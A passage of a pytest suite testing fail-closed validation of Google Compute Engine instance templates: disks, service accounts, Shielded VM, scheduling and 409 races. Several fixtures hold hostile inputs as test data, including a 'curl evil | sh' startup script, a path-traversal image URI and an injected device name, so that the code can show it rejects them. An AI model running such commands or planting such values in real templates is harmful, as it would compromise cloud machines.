            _template_boot_disk_matches(
                ro_tmpl,
                "hyperdisk-balanced",
                expected_disk_size_gb=150,
                expected_source_image=DEFAULT_BATCH_CONTAINER_IMAGE,
                expected_attached_disk_source="psp-ref-db-20261214-180000",
                expected_attached_disk_device_name="ref-db",
                expected_attached_disk_mode="READ_ONLY",
            )
            is True
        )
        # Mismatched source or mode fails closed
        assert (
            _template_boot_disk_matches(
                ro_tmpl,
                "hyperdisk-balanced",
                expected_disk_size_gb=150,
                expected_source_image=DEFAULT_BATCH_CONTAINER_IMAGE,
                expected_attached_disk_source="psp-ref-db-other",
                expected_attached_disk_device_name="ref-db",
                expected_attached_disk_mode="READ_ONLY",
            )
            is False
        )
        assert (
            _template_boot_disk_matches(
                ro_tmpl,
                "hyperdisk-balanced",
                expected_disk_size_gb=150,
                expected_source_image=DEFAULT_BATCH_CONTAINER_IMAGE,
                expected_attached_disk_source="psp-ref-db-20261214-180000",
                expected_attached_disk_device_name="ref-db",
                expected_attached_disk_mode="READ_WRITE",
            )
            is False
        )
        # Real proto with populated initialize_params on an attached disk must fail closed
        bad_proto = compute_v1.InstanceTemplate(properties=ro_tmpl.properties)
        bad_proto.properties.disks[1].initialize_params.disk_size_gb = 100
        assert (
            _template_boot_disk_matches(
                bad_proto,
                "hyperdisk-balanced",
                expected_disk_size_gb=150,
                expected_source_image=DEFAULT_BATCH_CONTAINER_IMAGE,
                expected_attached_disk_source="psp-ref-db-20261214-180000",
                expected_attached_disk_device_name="ref-db",
                expected_attached_disk_mode="READ_ONLY",
            )
            is False
        )

        # 2. Blue/green swap to a newer disk name produces a distinct template hash
        ro_link_v2 = get_or_create_instance_template(
            project_id="p",
            machine_type="n4-standard-8",
            network=net,
            subnet=sub,
            boot_disk_size_gb=150,
            source_image=DEFAULT_BATCH_CONTAINER_IMAGE,
            attached_disk_source="psp-ref-db-20261215-000000",
            attached_disk_device_name="ref-db",
            attached_disk_mode="READ_ONLY",
        )
        assert ro_link_v2 != ro_link

        # 3. Ephemeral scratch disk for Filestore-free DB downloads
        stage_link = get_or_create_instance_template(
            project_id="p",
            machine_type="n4-standard-2",
            network=net,
            subnet=sub,
            scratch_disk_size_gb=600,
        )
        stage_tmpl = inserted[-1]
        assert stage_link != ro_link
        assert len(stage_tmpl.properties.disks) == 2
        scratch = stage_tmpl.properties.disks[1]
        assert scratch.boot is False
        assert scratch.auto_delete is True
        assert scratch.type_ == "PERSISTENT"
        assert scratch.mode == "READ_WRITE"
        assert scratch.device_name == "db-stage"
        assert scratch.initialize_params.disk_type == "hyperdisk-balanced"
        assert scratch.initialize_params.disk_size_gb == 600

        # 4. Input validation: device-name collision, bad disk name, bad mode, bool scratch_disk_size_gb
        for bad_kwargs in (
            {
                "scratch_disk_size_gb": 200,
                "attached_disk_source": "psp-ref-db-1",
                "attached_disk_device_name": "db-stage",
            },
            {"attached_disk_source": "zones/us-central1-a/disks/ref-db"},
            {"attached_disk_source": "psp-ref-db-1", "attached_disk_mode": "READ_ONLY_MANY"},
            {"attached_disk_source": "psp-ref-db-1", "attached_disk_device_name": "BAD;DEV"},
            {"scratch_disk_size_gb": True},
            {"scratch_disk_size_gb": 3},
        ):
            with pytest.raises(ValueError):
                get_or_create_instance_template(
                    project_id="p",
                    machine_type="n4-standard-8",
                    network=net,
                    subnet=sub,
                    **bad_kwargs,  # type: ignore[arg-type]
                )

    @patch("google.cloud.compute_v1.InstanceTemplatesClient")
    def test_insert_http_409_conflict_recovers_concurrently_created_template(self, mock_client_cls):
        """HTTP 409 Conflict during concurrent insert() re-fetches and returns the existing template."""
        from google.api_core import exceptions as gexc

        client = MagicMock()
        mock_client_cls.return_value = client

        net = "projects/p/global/networks/vpc-1"
        sub = "projects/p/regions/us-central1/subnetworks/sub-1"
        concurrent = _make_mock_template(
            name="concurrent-template",
            network=net,
            subnet=sub,
            self_link="projects/p/global/instanceTemplates/concurrent-template",
            machine_type="n4-standard-8",
            disk_type="hyperdisk-balanced",
            disk_size_gb=150,
            source_image=DEFAULT_BATCH_CONTAINER_IMAGE,
            service_account_email="batch-compute-sa@p.iam.gserviceaccount.com",
        )
        client.get.side_effect = [gexc.NotFound("not yet created"), concurrent]
        client.insert.side_effect = gexc.Conflict("The resource already exists")

        link = get_or_create_instance_template(
            project_id="p",
            machine_type="n4-standard-8",
            network=net,
            subnet=sub,
            boot_disk_size_gb=150,
            source_image=DEFAULT_BATCH_CONTAINER_IMAGE,
        )
        assert link == concurrent.self_link
        assert client.insert.call_count == 1
        assert client.get.call_count == 2

    @patch("google.cloud.compute_v1.InstanceTemplatesClient")
    def test_fail_closed_invariants_and_mismatched_409_conflict_replacement(self, mock_client_cls):
        """Templates missing Shielded VM, with external IP, wrong SA, or unverified 409 are never reused."""
        from google.api_core import exceptions as gexc

        net = "projects/p/global/networks/vpc-1"
        sub = "projects/p/regions/us-central1/subnetworks/sub-1"
        msa_sa = "batch-msa-sa@p.iam.gserviceaccount.com"

        def _good_msa_template(name: str):
            return _make_mock_template(
                name=name,
                network=net,
                subnet=sub,
                self_link=f"projects/p/global/instanceTemplates/{name}",
                machine_type="n4-standard-8",
                disk_type="hyperdisk-balanced",
                disk_size_gb=150,
                source_image=DEFAULT_BATCH_CONTAINER_IMAGE,
                service_account_email=msa_sa,
            )

        bad_variants = [
            # External IP present
            _make_mock_template(
                "bad-ext-ip",
                net,
                sub,
                "projects/p/global/instanceTemplates/bad-ext-ip",
                machine_type="n4-standard-8",
                disk_type="hyperdisk-balanced",
                disk_size_gb=150,
                service_account_email=msa_sa,
                access_configs=[MagicMock()],
            ),
            # Secondary NIC present
            _make_mock_template(
                "bad-second-nic",
                net,
                sub,
                "projects/p/global/instanceTemplates/bad-second-nic",
                machine_type="n4-standard-8",
                disk_type="hyperdisk-balanced",
                disk_size_gb=150,
                service_account_email=msa_sa,
                extra_nics=[MagicMock(access_configs=[MagicMock()])],
            ),
            # Startup-script metadata injected
            _make_mock_template(
                "bad-metadata",
                net,
                sub,
                "projects/p/global/instanceTemplates/bad-metadata",
                machine_type="n4-standard-8",
                disk_type="hyperdisk-balanced",
                disk_size_gb=150,
                service_account_email=msa_sa,
                metadata_items=[MagicMock(key="startup-script", value="curl evil | sh")],
            ),
            # Unexpected extra disk attached
            _make_mock_template(
                "bad-extra-disk",
                net,
                sub,
                "projects/p/global/instanceTemplates/bad-extra-disk",
                machine_type="n4-standard-8",
                disk_type="hyperdisk-balanced",
                disk_size_gb=150,
                service_account_email=msa_sa,
                extra_disks=[MagicMock(type_="PERSISTENT", interface="NVME")],
            ),
            # Mismatched machine_type
            _make_mock_template(
                "bad-machine",
                net,
                sub,
                "projects/p/global/instanceTemplates/bad-machine",
                machine_type="c4-standard-16",
                disk_type="hyperdisk-balanced",
                disk_size_gb=150,
                service_account_email=msa_sa,
            ),
            # vTPM disabled
            _make_mock_template(
                "bad-vtpm",
                net,
                sub,
                "projects/p/global/instanceTemplates/bad-vtpm",
                machine_type="n4-standard-8",
                disk_type="hyperdisk-balanced",
                disk_size_gb=150,
                service_account_email=msa_sa,
                enable_vtpm=False,
            ),
            # Integrity monitoring disabled
            _make_mock_template(
                "bad-integrity",
                net,
                sub,
                "projects/p/global/instanceTemplates/bad-integrity",
                machine_type="n4-standard-8",
                disk_type="hyperdisk-balanced",
                disk_size_gb=150,
                service_account_email=msa_sa,
                enable_integrity_monitoring=False,
            ),
            # Wrong service account (batch-compute-sa instead of batch-msa-sa)
            _make_mock_template(
                "bad-sa",
                net,
                sub,
                "projects/p/global/instanceTemplates/bad-sa",
                machine_type="n4-standard-8",
                disk_type="hyperdisk-balanced",
                disk_size_gb=150,
                service_account_email="batch-compute-sa@p.iam.gserviceaccount.com",
            ),
        ]
        # Also test missing disks and missing shielded_instance_config (fail-closed)
        no_disks = _good_msa_template("no-disks")
        no_disks.properties.disks = []
        bad_variants.append(no_disks)
        no_shielded = _good_msa_template("no-shielded")
        no_shielded.properties.shielded_instance_config = None
        bad_variants.append(no_shielded)
        # External IPv6, IP forwarding, firewall tags, and SPOT scheduling on CPU template
        bad_variants.append(
            _make_mock_template(
                "bad-ipv6",
                net,
                sub,
                "projects/p/global/instanceTemplates/bad-ipv6",
                machine_type="n4-standard-8",
                disk_type="hyperdisk-balanced",
                disk_size_gb=150,
                service_account_email=msa_sa,
                ipv6_access_configs=[MagicMock()],
            )
        )
        bad_variants.append(
            _make_mock_template(
                "bad-ip-forward",
                net,
                sub,
                "projects/p/global/instanceTemplates/bad-ip-forward",
                machine_type="n4-standard-8",
                disk_type="hyperdisk-balanced",
                disk_size_gb=150,
                service_account_email=msa_sa,
                can_ip_forward=True,
            )
        )
        bad_variants.append(
            _make_mock_template(
                "bad-tags",
                net,
                sub,
                "projects/p/global/instanceTemplates/bad-tags",
                machine_type="n4-standard-8",
                disk_type="hyperdisk-balanced",
                disk_size_gb=150,
                service_account_email=msa_sa,
                tags_items=["allow-ssh"],
            )
        )
        spot_sched = MagicMock()
        spot_sched.provisioning_model = "SPOT"
        bad_variants.append(
            _make_mock_template(
                "bad-spot-cpu",
                net,
                sub,
                "projects/p/global/instanceTemplates/bad-spot-cpu",
                machine_type="n4-standard-8",
                disk_type="hyperdisk-balanced",
                disk_size_gb=150,
                service_account_email=msa_sa,
                scheduling=spot_sched,
            )
        )

        for bad_tmpl in bad_variants:
            client = MagicMock()
            mock_client_cls.return_value = client
            replacement = _good_msa_template(f"repl-{bad_tmpl.name}")
            client.get.side_effect = [bad_tmpl, gexc.NotFound("no replacement yet"), replacement]
            op = MagicMock()
            op.result.return_value = None
            client.insert.return_value = op

            link = get_or_create_instance_template(
                project_id="p",
                machine_type="n4-standard-8",
                network=net,
                subnet=sub,
                boot_disk_size_gb=150,
                source_image=DEFAULT_BATCH_CONTAINER_IMAGE,
                service_account_email=msa_sa,
            )
            assert link == replacement.self_link, f"Reused insecure template {bad_tmpl.name}"
            client.insert.assert_called_once()
            inserted_sa = (
                client.insert.call_args.kwargs["instance_template_resource"]
                .properties.service_accounts[0]
                .email
            )
            assert inserted_sa == msa_sa

        # HTTP 409 returning a mismatched template MUST create an isolated replacement template
        client_409 = MagicMock()
        mock_client_cls.return_value = client_409
        mismatched_409 = _make_mock_template(
            "stale-409",
            net,
            sub,
            "projects/p/global/instanceTemplates/stale-409",
            machine_type="n4-standard-8",
            disk_type="hyperdisk-balanced",
            disk_size_gb=150,
            service_account_email="batch-compute-sa@p.iam.gserviceaccount.com",
        )
        isolated_good = _good_msa_template("isolated-409")
        ok_op = MagicMock()
        ok_op.result.return_value = None
        client_409.get.side_effect = [gexc.NotFound("miss"), mismatched_409, isolated_good]
        client_409.insert.side_effect = [gexc.Conflict("409 race"), ok_op]

        link_409 = get_or_create_instance_template(
            project_id="p",
            machine_type="n4-standard-8",
            network=net,
            subnet=sub,
            boot_disk_size_gb=150,
            source_image=DEFAULT_BATCH_CONTAINER_IMAGE,
            service_account_email=msa_sa,
        )
        assert link_409 == isolated_good.self_link
        assert client_409.insert.call_count == 2
        first_name = client_409.insert.call_args_list[0].kwargs["instance_template_resource"].name
        second_name = client_409.insert.call_args_list[1].kwargs["instance_template_resource"].name
        assert second_name != first_name

        # Distinct template names between batch-compute-sa and batch-msa-sa
        seen_names: list[str] = []
        client_iso = MagicMock()
        mock_client_cls.return_value = client_iso

        def _record_insert(project: str, instance_template_resource):
            seen_names.append(instance_template_resource.name)
            op = MagicMock()
            op.result.return_value = None
            return op

        client_iso.insert.side_effect = _record_insert
        client_iso.get.side_effect = [
            gexc.NotFound("miss1"),
            _make_mock_template(
                "c1",
                net,
                sub,
                "projects/p/global/instanceTemplates/c1",
                machine_type="n4-standard-8",
                disk_type="hyperdisk-balanced",
                disk_size_gb=150,
                service_account_email="batch-compute-sa@p.iam.gserviceaccount.com",
            ),
            gexc.NotFound("miss2"),
            _good_msa_template("m1"),
        ]
        get_or_create_instance_template(
            project_id="p",
            machine_type="n4-standard-8",
            network=net,
            subnet=sub,
            boot_disk_size_gb=150,
            source_image=DEFAULT_BATCH_CONTAINER_IMAGE,
        )
        get_or_create_instance_template(
            project_id="p",
            machine_type="n4-standard-8",
            network=net,
            subnet=sub,
            boot_disk_size_gb=150,
            source_image=DEFAULT_BATCH_CONTAINER_IMAGE,
            service_account_email=msa_sa,
        )
        assert len(seen_names) == 2
        assert seen_names[0] != seen_names[1]

    @patch("google.cloud.compute_v1.InstanceTemplatesClient")
    def test_replacement_reuse_skips_insert_and_gpu_scheduling_invariants_enforced(
        self, mock_client_cls
    ):
        """Existing valid replacement is reused without HTTP 409; GPU FLEX_START & self-links validated."""
        from foldrun_app.core.batch import resolve_batch_network_and_subnet
        from foldrun_app.core.batch_templates import _template_scheduling_matches

        net = "projects/p/global/networks/vpc-1"
        sub = "projects/p/regions/us-central1/subnetworks/sub-1"
        msa_sa = "batch-msa-sa@p.iam.gserviceaccount.com"

        # 1. Self-link SUBNET_ID and network normalize to identical short resource paths
        norm_net, norm_sub = resolve_batch_network_and_subnet(
            project_id="p",
            region="us-central1",
            vpc_network=f"https://www.googleapis.com/compute/v1/{net}",
            subnet_name=f"https://www.googleapis.com/compute/v1/{sub}",
        )
        assert norm_net == net
        assert norm_sub == sub

        # 2. Existing valid deterministic replacement template is reused via client.get() with 0 inserts
        client = MagicMock()
        mock_client_cls.return_value = client
        bad_primary = _make_mock_template(
            "bad-primary",
            net,
            sub,
            "projects/p/global/instanceTemplates/bad-primary",
            machine_type="n4-standard-8",
            disk_type="hyperdisk-balanced",
            disk_size_gb=150,
            service_account_email="batch-compute-sa@p.iam.gserviceaccount.com",
        )
        good_replacement = _make_mock_template(
            "good-replacement",
            net,
            sub,
            "projects/p/global/instanceTemplates/good-replacement",
            machine_type="n4-standard-8",
            disk_type="hyperdisk-balanced",
            disk_size_gb=150,
            service_account_email=msa_sa,
        )
        client.get.side_effect = [bad_primary, good_replacement]
        link = get_or_create_instance_template(
            project_id="p",
            machine_type="n4-standard-8",
            network=net,
            subnet=sub,
            boot_disk_size_gb=150,
            source_image=DEFAULT_BATCH_CONTAINER_IMAGE,
            service_account_email=msa_sa,
        )
        assert link == good_replacement.self_link
        client.insert.assert_not_called()
        assert client.get.call_count == 2

        # 3. GPU FLEX_START verifies max_run_duration and reservation_affinity; non-flex rejects SPOT
        def _gpu_tmpl(
            *,
            pm: str = "FLEX_START",
            term: str = "DELETE",
            max_secs: int = 14400,
            res_type: str | None = "NO_RESERVATION",
        ) -> MagicMock:
            sched = MagicMock()
            sched.on_host_maintenance = "TERMINATE"
            sched.provisioning_model = pm
            sched.instance_termination_action = term
            sched.max_run_duration.seconds = max_secs
            res = None
            if res_type is not None:
                res = MagicMock()
                res.consume_reservation_type = res_type
            return _make_mock_template(
                "gpu-t",
                net,
                sub,
                "projects/p/global/instanceTemplates/gpu-t",
                machine_type="g2-standard-12",
                disk_type="pd-balanced",
                disk_size_gb=200,
                enable_secure_boot=False,
                service_account_email=msa_sa,
                scheduling=sched,
                reservation_affinity=res,
            )

        assert (
            _template_scheduling_matches(
                _gpu_tmpl(),
                accelerator_count=1,
                enable_flex_start=True,
                expected_max_run_duration_seconds=14400,
            )
            is True
        )
        assert (
            _template_scheduling_matches(
                _gpu_tmpl(max_secs=3600),
                accelerator_count=1,
                enable_flex_start=True,
                expected_max_run_duration_seconds=14400,
            )
            is False
        )
        assert (
            _template_scheduling_matches(
                _gpu_tmpl(res_type="ANY_RESERVATION"),
                accelerator_count=1,
                enable_flex_start=True,
                expected_max_run_duration_seconds=14400,
            )
            is False
        )
        assert (
            _template_scheduling_matches(
                _gpu_tmpl(res_type=None),
                accelerator_count=1,
                enable_flex_start=True,
                expected_max_run_duration_seconds=14400,
            )
            is False
        )
        assert (
            _template_scheduling_matches(
                _gpu_tmpl(pm="SPOT"),
                accelerator_count=1,
                enable_flex_start=False,
            )
            is False
        )
        assert (
            _template_scheduling_matches(
                _gpu_tmpl(pm="STANDARD"),
                accelerator_count=1,
                enable_flex_start=False,
            )
            is True
        )
        assert (
            _template_scheduling_matches(
                _gpu_tmpl(pm="STANDARD"),
                accelerator_count=-1,
                enable_flex_start=False,
            )
            is False
        )
        assert (
            _template_scheduling_matches(
                _gpu_tmpl(pm="STANDARD"),
                accelerator_count=True,  # type: ignore[arg-type]
                enable_flex_start=False,
            )
            is False
        )

    @patch("google.cloud.compute_v1.InstanceTemplatesClient")
    def test_template_disk_source_boot_scopes_and_input_validation(self, mock_client_cls):
        """Enforce disk source/boot/auto_delete/local-ssd, SA scopes, source_image regex, non-negative accelerator_count, and non-NotFound propagation."""
        from foldrun_app.core.batch import (
            _template_boot_disk_matches,
            _template_service_account_matches,
        )

        net = "projects/my-proj/global/networks/vpc-1"
        sub = "projects/my-proj/regions/us-central1/subnetworks/sub-1"
        msa_sa = "batch-msa-sa@my-proj.iam.gserviceaccount.com"

        # 1. Boot disk invariants: boot=False, auto_delete=False, or attached pre-existing source disk rejected
        bad_boot = _make_mock_template("b", net, sub, "l", service_account_email=msa_sa)
        bad_boot.properties.disks[0].boot = False
        assert _template_boot_disk_matches(bad_boot, "pd-balanced") is False

        bad_autodel = _make_mock_template("b", net, sub, "l", service_account_email=msa_sa)
        bad_autodel.properties.disks[0].auto_delete = False
        assert _template_boot_disk_matches(bad_autodel, "pd-balanced") is False

        bad_source = _make_mock_template("b", net, sub, "l", service_account_email=msa_sa)
        bad_source.properties.disks[0].source = "projects/my-proj/zones/us-central1-a/disks/evil"
        assert _template_boot_disk_matches(bad_source, "pd-balanced") is False

        # 2. Scratch disk invariants: must not be boot, must have auto_delete=True and disk_type=local-ssd
        good_scratch = MagicMock()
        good_scratch.boot = False
        good_scratch.auto_delete = True
        good_scratch.source = ""
        good_scratch.type_ = "SCRATCH"
        good_scratch.interface = "NVME"
        good_scratch.initialize_params.disk_type = "local-ssd"
        tmpl_with_ssd = _make_mock_template(
            "s", net, sub, "l", service_account_email=msa_sa, extra_disks=[good_scratch]
        )
        assert (
            _template_boot_disk_matches(tmpl_with_ssd, "pd-balanced", expected_ssd_count=1) is True
        )

        good_scratch.initialize_params.disk_type = "pd-standard"
        assert (
            _template_boot_disk_matches(tmpl_with_ssd, "pd-balanced", expected_ssd_count=1) is False
        )
        good_scratch.initialize_params.disk_type = "local-ssd"
        good_scratch.boot = True
        assert (
            _template_boot_disk_matches(tmpl_with_ssd, "pd-balanced", expected_ssd_count=1) is False
        )

        # 3. SA scopes must match cloud-platform exactly
        bad_scopes = _make_mock_template("sc", net, sub, "l", service_account_email=msa_sa)
        bad_scopes.properties.service_accounts[0].scopes = [
            "https://www.googleapis.com/auth/devstorage.read_only"
        ]
        assert _template_service_account_matches(bad_scopes, msa_sa) is False

        # 4. Entry validation: negative/bool accelerator_count and malformed source_image fail closed
        with pytest.raises(ValueError, match="accelerator_count"):
            get_or_create_instance_template(
                project_id="my-proj",
                machine_type="n4-standard-8",
                network=net,
                subnet=sub,
                accelerator_count=-1,
            )
        with pytest.raises(ValueError, match="accelerator_count"):
            get_or_create_instance_template(
                project_id="my-proj",
                machine_type="n4-standard-8",
                network=net,
                subnet=sub,
                accelerator_count=True,  # type: ignore[arg-type]
            )
        with pytest.raises(ValueError, match="Invalid GCE source_image URI"):
            get_or_create_instance_template(
                project_id="my-proj",
                machine_type="n4-standard-8",
                network=net,
                subnet=sub,
                source_image="projects/evil/global/images/../../bad",
            )

        # 5. Non-NotFound API errors (e.g. PermissionDenied) propagate instead of silently recreating
        client = MagicMock()
        mock_client_cls.return_value = client
        client.get.side_effect = gexc.PermissionDenied("403 forbidden")
        with pytest.raises(gexc.PermissionDenied):
            get_or_create_instance_template(
                project_id="my-proj",
                machine_type="n4-standard-8",
                network=net,
                subnet=sub,
            )
        client.insert.assert_not_called()

    @patch("google.cloud.compute_v1.InstanceTemplatesClient")
    def test_real_proto_disk_matching_rejects_tampered_ref_db_and_stage_disks(
        self, mock_client_cls
    ):
        """Real compute_v1.InstanceTemplate proto verification rejects tampered ref-db and db-stage initialize_params."""
        from google.cloud import compute_v1

        from foldrun_app.core.batch import _template_boot_disk_matches

        net = "projects/my-proj/global/networks/vpc-1"
        sub = "projects/my-proj/regions/us-central1/subnetworks/sub-1"
        sa_email = "batch-compute-sa@my-proj.iam.gserviceaccount.com"
        boot_img = "projects/debian-cloud/global/images/family/debian-12"
        disk_source = "psp-ref-db-20261214-180000"

        def _build_real_template(
            *,
            name: str,
            extra_disk: compute_v1.AttachedDisk,
        ) -> compute_v1.InstanceTemplate:
            boot = compute_v1.AttachedDisk(
                boot=True,
                auto_delete=True,
                type_="PERSISTENT",
                initialize_params=compute_v1.AttachedDiskInitializeParams(
                    disk_type="hyperdisk-balanced",
                    disk_size_gb=50,
                    source_image=boot_img,
                ),
            )
            props = compute_v1.InstanceProperties(
                machine_type="n4-standard-8",
                disks=[boot, extra_disk],
                network_interfaces=[compute_v1.NetworkInterface(network=net, subnetwork=sub)],
                service_accounts=[
                    compute_v1.ServiceAccount(
                        email=sa_email,
                        scopes=["https://www.googleapis.com/auth/cloud-platform"],
                    )
                ],
                shielded_instance_config=compute_v1.ShieldedInstanceConfig(
                    enable_secure_boot=True,
                    enable_vtpm=True,
                    enable_integrity_monitoring=True,
                ),
                scheduling=compute_v1.Scheduling(
                    provisioning_model="STANDARD",
                    on_host_maintenance="MIGRATE",
                ),
            )
            return compute_v1.InstanceTemplate(
                name=name,
                self_link=f"projects/my-proj/global/instanceTemplates/{name}",
                properties=props,
            )

        # 1. Valid real proto ref-db template matches & is reused without insert
        valid_ref_disk = compute_v1.AttachedDisk(
            boot=False,
            auto_delete=False,
            type_="PERSISTENT",
            mode="READ_ONLY",
            device_name="ref-db",
            source=disk_source,
        )
        valid_ref_tmpl = _build_real_template(name="valid-ref", extra_disk=valid_ref_disk)
        assert (
            _template_boot_disk_matches(
                valid_ref_tmpl,
                "hyperdisk-balanced",
                expected_disk_size_gb=50,
                expected_source_image=boot_img,
                expected_attached_disk_source=disk_source,
                expected_attached_disk_device_name="ref-db",
                expected_attached_disk_mode="READ_ONLY",
            )
            is True
        )

        client = MagicMock()
        mock_client_cls.return_value = client
        client.get.return_value = valid_ref_tmpl
        reused_link = get_or_create_instance_template(
            project_id="my-proj",
            machine_type="n4-standard-8",
            network=net,
            subnet=sub,
            attached_disk_source=disk_source,
            attached_disk_device_name="ref-db",
            attached_disk_mode="READ_ONLY",
        )
        assert reused_link == valid_ref_tmpl.self_link
        client.insert.assert_not_called()

        # 2. Tampered ref-db initialize_params (source_snapshot, disk_name, provisioned_throughput) rejected
        for tamper_kwargs in (
            {"source_snapshot": "projects/my-proj/global/snapshots/evil-snap"},
            {"disk_name": "tampered-disk-name"},
            {"provisioned_throughput": 500},
        ):
            tampered_ref = compute_v1.AttachedDisk(
                boot=False,
                auto_delete=False,
                type_="PERSISTENT",
                mode="READ_ONLY",
                device_name="ref-db",
                source=disk_source,
                initialize_params=compute_v1.AttachedDiskInitializeParams(**tamper_kwargs),
            )
            tampered_tmpl = _build_real_template(name="tampered-ref", extra_disk=tampered_ref)
            assert (
                _template_boot_disk_matches(
                    tampered_tmpl,
                    "hyperdisk-balanced",
                    expected_disk_size_gb=50,
                    expected_source_image=boot_img,
                    expected_attached_disk_source=disk_source,
                    expected_attached_disk_device_name="ref-db",
                    expected_attached_disk_mode="READ_ONLY",
                )
                is False
            ), f"Failed to reject tampered ref-db initialize_params: {tamper_kwargs}"

            # get_or_create_instance_template must NOT reuse tampered template
            client.reset_mock()
            replacement = _build_real_template(name="fresh-ref-repl", extra_disk=valid_ref_disk)
            client.get.side_effect = [tampered_tmpl, gexc.NotFound("no repl yet"), replacement]
            op = MagicMock()
            op.result.return_value = None
            client.insert.return_value = op
            link = get_or_create_instance_template(
                project_id="my-proj",
                machine_type="n4-standard-8",
                network=net,
                subnet=sub,
                attached_disk_source=disk_source,
                attached_disk_device_name="ref-db",
                attached_disk_mode="READ_ONLY",
            )
            assert link == replacement.self_link
            client.insert.assert_called_once()

        # 3. Valid real proto db-stage scratch disk matches; tampered source_snapshot/size/type rejected
        valid_stage_disk = compute_v1.AttachedDisk(
            boot=False,
            auto_delete=True,
            type_="PERSISTENT",
            mode="READ_WRITE",
            device_name="db-stage",
            initialize_params=compute_v1.AttachedDiskInitializeParams(
                disk_type="hyperdisk-balanced",
                disk_size_gb=200,
            ),
        )
        valid_stage_tmpl = _build_real_template(name="valid-stage", extra_disk=valid_stage_disk)
        assert (
            _template_boot_disk_matches(
                valid_stage_tmpl,
                "hyperdisk-balanced",
                expected_disk_size_gb=50,
                expected_source_image=boot_img,
                expected_scratch_disk_size_gb=200,
            )
            is True
        )

        for stage_init_kwargs in (
            {
                "disk_type": "hyperdisk-balanced",
                "disk_size_gb": 200,
                "source_snapshot": "projects/my-proj/global/snapshots/evil-snap",
            },
            {"disk_type": "hyperdisk-balanced", "disk_size_gb": 150},
            {"disk_type": "pd-balanced", "disk_size_gb": 200},
        ):
            bad_stage_disk = compute_v1.AttachedDisk(
                boot=False,
                auto_delete=True,
                type_="PERSISTENT",
                mode="READ_WRITE",
                device_name="db-stage",
                initialize_params=compute_v1.AttachedDiskInitializeParams(**stage_init_kwargs),
            )
            bad_stage_tmpl = _build_real_template(name="bad-stage", extra_disk=bad_stage_disk)
            assert (
                _template_boot_disk_matches(
                    bad_stage_tmpl,
                    "hyperdisk-balanced",
                    expected_disk_size_gb=50,
                    expected_source_image=boot_img,
                    expected_scratch_disk_size_gb=200,
                )
                is False
            ), f"Failed to reject tampered db-stage initialize_params: {stage_init_kwargs}"

            client.reset_mock()
            stage_repl = _build_real_template(name="fresh-stage-repl", extra_disk=valid_stage_disk)
            client.get.side_effect = [bad_stage_tmpl, gexc.NotFound("no repl yet"), stage_repl]
            op = MagicMock()
            op.result.return_value = None
            client.insert.return_value = op
            link = get_or_create_instance_template(
                project_id="my-proj",
                machine_type="n4-standard-8",
                network=net,
                subnet=sub,
                scratch_disk_size_gb=200,
            )
            assert link == stage_repl.self_link
            client.insert.assert_called_once()
